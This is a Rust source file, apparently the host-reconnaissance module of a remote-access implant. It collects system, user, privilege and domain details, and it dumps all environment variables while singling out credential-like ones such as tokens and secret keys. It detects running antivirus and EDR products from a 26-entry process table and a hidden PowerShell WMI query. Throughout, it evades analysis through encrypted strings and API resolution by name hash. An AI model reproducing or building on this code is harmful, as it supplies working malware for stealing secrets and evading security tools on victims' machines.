// src/agent/scripting/sysinfo.rs
use rhai::Engine;
use serde_json::json;
use crate::strcrypt_rt;
use strcrypt::aes_str;

pub fn register(engine: &mut Engine) {

    engine.register_fn(&aes_str!("internal_hostname"), || -> String {
        sys_info::hostname().unwrap_or_else(|_| aes_str!("unknown"))
    });

    engine.register_fn(&aes_str!("internal_username"), || -> String {
        #[cfg(target_os = "windows")]
        {
            std::env::var(aes_str!("USERNAME")).unwrap_or_else(|_| whoami_native())
        }
        #[cfg(not(target_os = "windows"))]
        {
            std::env::var(aes_str!("USER"))
                .or_else(|_| std::env::var(aes_str!("LOGNAME")))
                .unwrap_or_else(|_| whoami_native())
        }
    });

    // Exposes utils::get_network_interfaces() - already cross-platform.
    // Returns JSON: [{name, mac, ipv4, ipv6, flags}]
    engine.register_fn(&aes_str!("internal_network_interfaces"), || -> String {
        let ifaces = crate::utils::get_network_interfaces();
        serde_json::to_string(&ifaces).unwrap_or("[]".into())
    });

    engine.register_fn(&aes_str!("internal_uptime"), || -> String {
        #[cfg(not(target_os = "windows"))]
        {
            sys_info::boottime()
                .map(|t| {
                    let now = std::time::SystemTime::now()
                        .duration_since(std::time::UNIX_EPOCH)
                        .unwrap_or_default()
                        .as_secs();
                    ((now - t.tv_sec as u64) as i64).to_string()
                })
                .unwrap_or_else(|_| aes_str!("-1"))
        }
        #[cfg(target_os = "windows")]
        {
            // Lazily resolved from kernel32.dll by name hash (import-table hygiene).
            unsafe fn GetTickCount64() -> u64 {
                type F = unsafe extern "system" fn() -> u64;
                static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
                let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetTickCount64")));
                // resolve_ptr returns 0 when the export (or its forwarder chain)
                // cannot be resolved - never transmute+call that (instant AV).
                if p == 0 { return 0; }

                let f: F = unsafe { std::mem::transmute(p) };
                unsafe { f() }
            }
            ((unsafe { GetTickCount64() } / 1000) as i64).to_string()
        }
    });

    engine.register_fn(&aes_str!("internal_disk_info"), || -> String {
        match sys_info::disk_info() {
            Ok(di) => json!({
                aes_str!("total_kb").as_str(): di.total,
                aes_str!("free_kb").as_str():  di.free,
            }).to_string(),
            Err(e) => format!("{}{}", aes_str!("Error: "), e),
        }
    });

    // Convenience: returns the full sysinfo blob as JSON.
    engine.register_fn(&aes_str!("internal_sysinfo_json"), || -> String {
        json!({
            aes_str!("hostname").as_str(): sys_info::hostname().unwrap_or_default(),
            aes_str!("os_type").as_str():  sys_info::os_type().unwrap_or_default(),
            aes_str!("os_release").as_str(): sys_info::os_release().unwrap_or_default(),
            aes_str!("cpu_num").as_str():  sys_info::cpu_num().unwrap_or(0),
            aes_str!("mem_total_kb").as_str(): sys_info::mem_info().map(|m| m.total).unwrap_or(0),
            aes_str!("mem_free_kb").as_str():  sys_info::mem_info().map(|m| m.free).unwrap_or(0),
        }).to_string()
    });
}

fn whoami_native() -> String {
    #[cfg(target_os = "windows")]
    unsafe {
        // Lazily resolved from advapi32.dll by name hash (import-table hygiene).
        unsafe fn GetUserNameA(buf: *mut i8, sz: *mut u32) -> i32 {
            type F = unsafe extern "system" fn(*mut i8, *mut u32) -> i32;
            static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"advapi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetUserNameA")));
            // resolve_ptr returns 0 when the export (or its forwarder chain)
            // cannot be resolved - never transmute+call that (instant AV).
            if p == 0 { return 0; }

            let f: F = unsafe { std::mem::transmute(p) };
            unsafe { f(buf, sz) }
        }
        let mut buf = vec![0i8; 256];
        let mut sz  = 256u32;
        if GetUserNameA(buf.as_mut_ptr(), &mut sz) != 0 {
            return String::from_utf8_lossy(
                &buf[..sz.saturating_sub(1) as usize]
                    .iter().map(|&b| b as u8).collect::<Vec<_>>()
            ).to_string();
        }
        aes_str!("unknown")
    }
    #[cfg(not(target_os = "windows"))]
    {
        unsafe {
            let uid = libc::getuid();
            let pw  = libc::getpwuid(uid);
            if !pw.is_null() {
                let cstr = std::ffi::CStr::from_ptr((*pw).pw_name);
                return cstr.to_string_lossy().to_string();
            }
        }
        aes_str!("unknown")
    }
}

// ── A5 recon enrichment ──────────────────────────────
// internal_sysinfo_ex(): enriched one-shot host survey as JSON:
// {hostname, os_type, os_release, cpu_num, mem_total_kb, mem_free_kb,
// uptime_secs, boot_time, username, elevated, domain, domain_joined,
// av_edr[], drives[], env{}, env_secrets{}}
// Registered from scripting/mod.rs in the delimited A5 block.
pub fn register_ex(engine: &mut Engine) {
    engine.register_fn(&aes_str!("internal_sysinfo_ex"), || -> String {
        sysinfo_ex_json()
    });
}

/// BLUF: one JSON blob with the enriched host survey.
fn sysinfo_ex_json() -> String {
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs() as i64;
    let uptime = uptime_secs();
    let boot_time = if uptime >= 0 { now - uptime } else { 0 };
    let (domain, domain_joined) = domain_info();
    let mem_total = sys_info::mem_info().map(|m| m.total).unwrap_or(0);
    let mem_free  = sys_info::mem_info().map(|m| m.free).unwrap_or(0);

    // Full environment dump plus the highlighted secret-looking subset.
    let mut env_map = serde_json::Map::new();
    let mut env_secrets = serde_json::Map::new();
    for (k, v) in std::env::vars() {
        if is_secret_env_name(&k) {
            env_secrets.insert(k.clone(), serde_json::Value::String(v.clone()));
        }
        env_map.insert(k, serde_json::Value::String(v));
    }

    json!({
        aes_str!("hostname").as_str():     sys_info::hostname().unwrap_or_default(),
        aes_str!("os_type").as_str():      sys_info::os_type().unwrap_or_default(),
        aes_str!("os_release").as_str():   sys_info::os_release().unwrap_or_default(),
        aes_str!("cpu_num").as_str():      sys_info::cpu_num().unwrap_or(0),
        aes_str!("mem_total_kb").as_str(): mem_total,
        aes_str!("mem_free_kb").as_str():  mem_free,
        aes_str!("uptime_secs").as_str():  uptime,
        aes_str!("boot_time").as_str():    boot_time,
        aes_str!("username").as_str():     current_username(),
        aes_str!("elevated").as_str():     is_elevated(),
        aes_str!("domain").as_str():       domain,
        aes_str!("domain_joined").as_str(): domain_joined,
        aes_str!("av_edr").as_str():       av_edr_list(),
        aes_str!("drives").as_str():       drives_json(),
        aes_str!("env").as_str():          serde_json::Value::Object(env_map),
        aes_str!("env_secrets").as_str():  serde_json::Value::Object(env_secrets),
    }).to_string()
}

/// True when an environment variable name looks credential-bearing.
/// Pure - unit tested.
pub(crate) fn is_secret_env_name(name: &str) -> bool {
    let n = name.to_ascii_lowercase();
    const HINTS: [&str; 10] = [
        "key", "token", "secret", "passwd", "password",
        "credential", "apikey", "api_key", "auth", "private",
    ];
    HINTS.iter().any(|h| n.contains(h))
}

/// Known AV/EDR markers: (process-name substring, product label).
/// Pure table - the classifier below is unit tested.
const EDR_PROCESS_HINTS: [(&str, &str); 26] = [
    ("msmpeng",        "Windows Defender"),
    ("mssense",        "Defender for Endpoint"),
    ("csagent",        "CrowdStrike Falcon"),
    ("csfalcon",       "CrowdStrike Falcon"),
    ("falcon-sensor",  "CrowdStrike Falcon"),
    ("sentinelagent",  "SentinelOne"),
    ("sentinelone",    "SentinelOne"),
    ("cbcomms",        "Carbon Black"),
    ("repMgr",         "Carbon Black"),
    ("cylancesvc",     "Cylance"),
    ("cyserver",       "Cortex XDR"),
    ("cytray",         "Cortex XDR"),
    ("xagt",           "FireEye HX"),
    ("avp.exe",        "Kaspersky"),
    ("bdagent",        "Bitdefender"),
    ("avguard",        "Avira"),
    ("avastsvc",       "Avast"),
    ("avgsvc",         "AVG"),
    ("savservice",     "Sophos"),
    ("sophos",         "Sophos"),
    ("ekrn",           "ESET"),
    ("mcshield",       "McAfee"),
    ("taniumclient",   "Tanium"),
    ("wrsa",           "Webroot"),
    ("clamd",          "ClamAV"),
    ("elastic-endpoint", "Elastic Defend"),
];

/// Classify a list of running-process names into AV/EDR product labels.
/// Pure - unit tested. Matching is case-insensitive substring, deduped.
pub(crate) fn classify_edr(process_names: &[String]) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for pname in process_names {
        let lower = pname.to_ascii_lowercase();
        for (hint, product) in EDR_PROCESS_HINTS {
            if lower.contains(&hint.to_ascii_lowercase()) && !out.iter().any(|p| p == product) {
                out.push(product.to_string());
            }
        }
    }
    out
}

/// Uptime in seconds; -1 when unavailable.
fn uptime_secs() -> i64 {
    #[cfg(not(target_os = "windows"))]
    {
        sys_info::boottime()
            .map(|t| {
                let now = std::time::SystemTime::now()
                    .duration_since(std::time::UNIX_EPOCH)
                    .unwrap_or_default()
                    .as_secs();
                (now as i64) - (t.tv_sec as i64)
            })
            .unwrap_or(-1)
    }
    #[cfg(target_os = "windows")]
    {
        unsafe fn GetTickCount64() -> u64 {
            type F = unsafe extern "system" fn() -> u64;
            static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetTickCount64")));
            // resolve_ptr returns 0 when the export (or its forwarder chain)
            // cannot be resolved - never transmute+call that (instant AV).
            if p == 0 { return 0; }

            let f: F = unsafe { std::mem::transmute(p) };
            unsafe { f() }
        }
        (unsafe { GetTickCount64() } / 1000) as i64
    }
}

/// Current user, best-effort (mirrors the internal_username logic).
fn current_username() -> String {
    #[cfg(target_os = "windows")]
    {
        std::env::var(aes_str!("USERNAME")).unwrap_or_else(|_| whoami_native())
    }
    #[cfg(not(target_os = "windows"))]
    {
        std::env::var(aes_str!("USER"))
            .or_else(|_| std::env::var(aes_str!("LOGNAME")))
            .unwrap_or_else(|_| whoami_native())
    }
}

fn is_elevated() -> bool {
    #[cfg(target_os = "windows")]
    {
        unsafe { super::win_ffi::win_ext::IsUserAnAdmin() != 0 }
    }
    #[cfg(not(target_os = "windows"))]
    {
        unsafe { libc::geteuid() == 0 }
    }
}

/// (domain, joined) - Windows: NetGetJoinInformation via lazy resolve;
/// Linux: /etc/resolv.conf domain/search lines.
fn domain_info() -> (String, bool) {
    #[cfg(target_os = "windows")]
    {
        // NetGetJoinInformation(netapi32): the authoritative join state -
        // env USERDOMAIN alone cannot distinguish workgroup from domain.
        unsafe fn NetGetJoinInformation(server: *const u16, name: *mut *mut u16, status: *mut u32) -> u32 {
            type F = unsafe extern "system" fn(*const u16, *mut *mut u16, *mut u32) -> u32;
            static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"netapi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"NetGetJoinInformation")));
            // resolve_ptr returns 0 when the export (or its forwarder chain)
            // cannot be resolved - never transmute+call that (instant AV).
            if p == 0 { return 126; }

            let f: F = unsafe { std::mem::transmute(p) };
            unsafe { f(server, name, status) }
        }
        unsafe fn NetApiBufferFree(buf: *mut std::ffi::c_void) -> u32 {
            type F = unsafe extern "system" fn(*mut std::ffi::c_void) -> u32;
            static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"netapi32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"NetApiBufferFree")));
            // resolve_ptr returns 0 when the export (or its forwarder chain)
            // cannot be resolved - never transmute+call that (instant AV).
            if p == 0 { return 0; }

            let f: F = unsafe { std::mem::transmute(p) };
            unsafe { f(buf) }
        }
        const NETSETUP_DOMAIN_NAME: u32 = 3;
        unsafe {
            let mut name_ptr: *mut u16 = std::ptr::null_mut();
            let mut status: u32 = 0;
            if NetGetJoinInformation(std::ptr::null(), &mut name_ptr, &mut status) == 0
                && !name_ptr.is_null()
            {
                let mut len = 0usize;
                while *name_ptr.add(len) != 0 { len += 1; }
                let name = String::from_utf16_lossy(std::slice::from_raw_parts(name_ptr, len));
                NetApiBufferFree(name_ptr as *mut std::ffi::c_void);
                // status 3 = domain member; 1 = workgroup member.
                return (name, status == NETSETUP_DOMAIN_NAME);
            }
        }
        (String::new(), false)
    }
    #[cfg(not(target_os = "windows"))]
    {
        if let Ok(resolv) = std::fs::read_to_string(aes_str!("/etc/resolv.conf")) {
            for line in resolv.lines() {
                let t = line.trim();
                if let Some(rest) = t.strip_prefix("domain ").or_else(|| t.strip_prefix("search ")) {
                    let d = rest.split_whitespace().next().unwrap_or("").to_string();
                    if !d.is_empty() {
                        return (d, true);
                    }
                }
            }
        }
        (String::new(), false)
    }
}

/// AV/EDR products: running-process heuristics on both platforms, plus the
/// WMI SecurityCenter2 enrollment list on Windows (best-effort).
fn av_edr_list() -> Vec<String> {
    let mut found = classify_edr(&running_process_names());
    #[cfg(target_os = "windows")]
    {
        for name in wmi_securitycenter_av() {
            if !found.iter().any(|p| p == &name) {
                found.push(name);
            }
        }
    }
    found
}

/// Names (lowercase, basename only) of running processes.
fn running_process_names() -> Vec<String> {
    let mut names = Vec::new();
    #[cfg(target_os = "linux")]
    {
        if let Ok(rd) = std::fs::read_dir(aes_str!("/proc")) {
            for e in rd.flatten() {
                let p = e.path();
                if !p.is_dir() { continue; }
                let is_pid = p.file_name().and_then(|n| n.to_str())
                    .map(|s| s.chars().all(|c| c.is_ascii_digit())).unwrap_or(false);
                if !is_pid { continue; }
                if let Ok(comm) = std::fs::read_to_string(p.join(aes_str!("comm"))) {
                    names.push(comm.trim().to_string());
                }
            }
        }
    }
    #[cfg(target_os = "windows")]
    {
        // "PID|Name" lines from the Toolhelp snapshot in utils.
        for line in crate::utils::get_process_list().lines() {
            if let Some((_, name)) = line.split_once('|') {
                names.push(name.trim().to_string());
            }
        }
    }
    names
}

/// WMI-backed AV enrollment list (root\SecurityCenter2). Best-effort: empty
/// on failure/timeout. spawn_shell wraps the body in a hidden
/// `powershell -Command` already, so this is the raw PS command.
#[cfg(target_os = "windows")]
fn wmi_securitycenter_av() -> Vec<String> {
    let cmd = aes_str!("Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | Select-Object -ExpandProperty displayName");
    let (out, _err, _code) = crate::utils::execute_shell_command_timeout(
        &cmd, std::time::Duration::from_secs(20));
    out.lines()
        .map(|l| l.trim().to_string())
        .filter(|l| !l.is_empty())
        .collect()
}

/// Drive inventory: Windows = drive letters + type + space; Linux = real
/// filesystem mounts from /proc/mounts + statvfs space.
fn drives_json() -> serde_json::Value {
    #[cfg(target_os = "windows")]
    {
        unsafe fn GetLogicalDrives() -> u32 {
            type F = unsafe extern "system" fn() -> u32;
            static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetLogicalDrives")));
            // resolve_ptr returns 0 when the export (or its forwarder chain)
            // cannot be resolved - never transmute+call that (instant AV).
            if p == 0 { return 0; }

            let f: F = unsafe { std::mem::transmute(p) };
            unsafe { f() }
        }
        unsafe fn GetDriveTypeA(root: *const i8) -> u32 {
            type F = unsafe extern "system" fn(*const i8) -> u32;
            static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetDriveTypeA")));
            // resolve_ptr returns 0 when the export (or its forwarder chain)
            // cannot be resolved - never transmute+call that (instant AV).
            if p == 0 { return 0; }

            let f: F = unsafe { std::mem::transmute(p) };
            unsafe { f(root) }
        }
        unsafe fn GetDiskFreeSpaceExA(root: *const i8, free_caller: *mut u64, total: *mut u64, total_free: *mut u64) -> i32 {
            type F = unsafe extern "system" fn(*const i8, *mut u64, *mut u64, *mut u64) -> i32;
            static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
            let p = *P.get_or_init(|| crate::agent::injection::win_resolve::resolve_ptr(b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"GetDiskFreeSpaceExA")));
            // resolve_ptr returns 0 when the export (or its forwarder chain)
            // cannot be resolved - never transmute+call that (instant AV).
            if p == 0 { return 0; }

            let f: F = unsafe { std::mem::transmute(p) };
            unsafe { f(root, free_caller, total, total_free) }
        }
        let mut drives = Vec::new();
        let mask = unsafe { GetLogicalDrives() };
        for i in 0..26u32 {
            if mask & (1 << i) == 0 { continue; }
            let letter = (b'A' + i as u8) as char;
            let root = format!("{}:\\", letter);
            let c_root = std::ffi::CString::new(root.clone()).unwrap_or_default();
            let dtype = unsafe { GetDriveTypeA(c_root.as_ptr()) };
            let kind = match dtype {
                2 => aes_str!("removable"),
                3 => aes_str!("fixed"),
                4 => aes_str!("remote"),
                5 => aes_str!("cdrom"),
                6 => aes_str!("ramdisk"),
                _ => aes_str!("unknown"),
            };
            let mut total: u64 = 0;
            let mut free: u64 = 0;
            unsafe {
                GetDiskFreeSpaceExA(c_root.as_ptr(), std::ptr::null_mut(),
                    &mut total, &mut free);
            }
            drives.push(json!({
                aes_str!("mount").as_str(): root,
                aes_str!("type").as_str(): kind,
                aes_str!("total_bytes").as_str(): total,
                aes_str!("free_bytes").as_str(): free,
            }));
        }
        return serde_json::Value::Array(drives);
    }
    #[cfg(not(target_os = "windows"))]
    {
        let mut drives = Vec::new();
        if let Ok(mounts) = std::fs::read_to_string(aes_str!("/proc/mounts")) {
            for line in mounts.lines() {
                let f: Vec<&str> = line.split_whitespace().collect();
                if f.len() < 3 { continue; }
                let (dev, mnt, fstype) = (f[0], f[1], f[2]);
                // Real filesystems only: block devices and network mounts.
                if !dev.starts_with("/dev/") && fstype != "nfs" && fstype != "cifs" {
                    continue;
                }
                let (mut total, mut free) = (0u64, 0u64);
                let c = std::ffi::CString::new(mnt).unwrap_or_default();
                unsafe {
                    let mut st: libc::statvfs = std::mem::zeroed();
                    if libc::statvfs(c.as_ptr(), &mut st) == 0 {
                        total = st.f_blocks as u64 * st.f_frsize as u64;
                        free  = st.f_bavail as u64 * st.f_frsize as u64;
                    }
                }
                drives.push(json!({
                    aes_str!("mount").as_str(): mnt,
                    aes_str!("type").as_str(): fstype,
                    aes_str!("device").as_str(): dev,
                    aes_str!("total_bytes").as_str(): total,
                    aes_str!("free_bytes").as_str(): free,
                }));
            }
        }
        serde_json::Value::Array(drives)
    }
}

#[cfg(test)]
mod tests {

    // Pin the zero-resolve guard convention: resolve_ptr returns 0 when
    // an export cannot be resolved; every wrapper in this file bails with
    // a type-appropriate failure value instead of transmuting+calling
    // address 0 (instant AV).
    #[test]
    fn guard_zero_resolve_convention() {
        use crate::agent::injection::win_resolve::unresolved;
        assert!(unresolved(0), "zero pointer is the only unresolved sentinel");
        assert!(!unresolved(1));
        assert!(!unresolved(usize::MAX));

        // NetGetJoinInformation guards to 126 (ERROR_MOD_NOT_FOUND), not
        // 0 (NERR_Success): a phantom success would dereference an
        // unwritten out-pointer. GetTickCount64 guards to 0 (zero uptime).
        const NERR_SUCCESS: u32 = 0;
        assert_ne!(126u32, NERR_SUCCESS);
    }
    use super::*;

    #[test]
    fn sysinfo_ex_serializes_expected_keys() {
        let v: serde_json::Value = serde_json::from_str(&sysinfo_ex_json())
            .expect("sysinfo_ex must emit valid JSON");
        for key in ["hostname", "os_type", "uptime_secs", "boot_time",
                    "username", "elevated", "domain", "domain_joined",
                    "av_edr", "drives", "env", "env_secrets"] {
            assert!(v.get(key).is_some(), "missing key {}", key);
        }
        assert!(v["av_edr"].is_array());
        assert!(v["drives"].is_array());
        assert!(v["env"].is_object());
        assert!(v["elevated"].is_boolean());
    }

    #[test]
    fn sysinfo_ex_env_secrets_are_a_subset_of_env() {
        let v: serde_json::Value = serde_json::from_str(&sysinfo_ex_json()).unwrap();
        let env = v["env"].as_object().unwrap();
        for (k, _) in v["env_secrets"].as_object().unwrap() {
            assert!(env.contains_key(k), "secret {} must also appear in env", k);
        }
    }

    #[test]
    fn secret_env_name_classifier() {
        assert!(is_secret_env_name("AWS_SECRET_ACCESS_KEY"));
        assert!(is_secret_env_name("GITHUB_TOKEN"));
        assert!(is_secret_env_name("MY_API_KEY"));
        assert!(!is_secret_env_name("PATH"));
        assert!(!is_secret_env_name("HOME"));
    }

    #[test]
    fn edr_classifier_matches_known_products() {
        let procs = vec![
            "MsMpEng.exe".to_string(),
            "csagent.exe".to_string(),
            "firefox.exe".to_string(),
        ];
        let found = classify_edr(&procs);
        assert!(found.iter().any(|p| p == "Windows Defender"));
        assert!(found.iter().any(|p| p == "CrowdStrike Falcon"));
        assert!(!found.iter().any(|p| p == "ESET"));
    }

    #[test]
    fn edr_classifier_dedupes_products() {
        let procs = vec!["csagent.exe".to_string(), "csfalconservice.exe".to_string()];
        let found = classify_edr(&procs);
        let count = found.iter().filter(|p| *p == "CrowdStrike Falcon").count();
        assert_eq!(count, 1, "product must appear once");
    }

    #[test]
    fn edr_classifier_empty_input() {
        assert!(classify_edr(&[]).is_empty());
    }
}
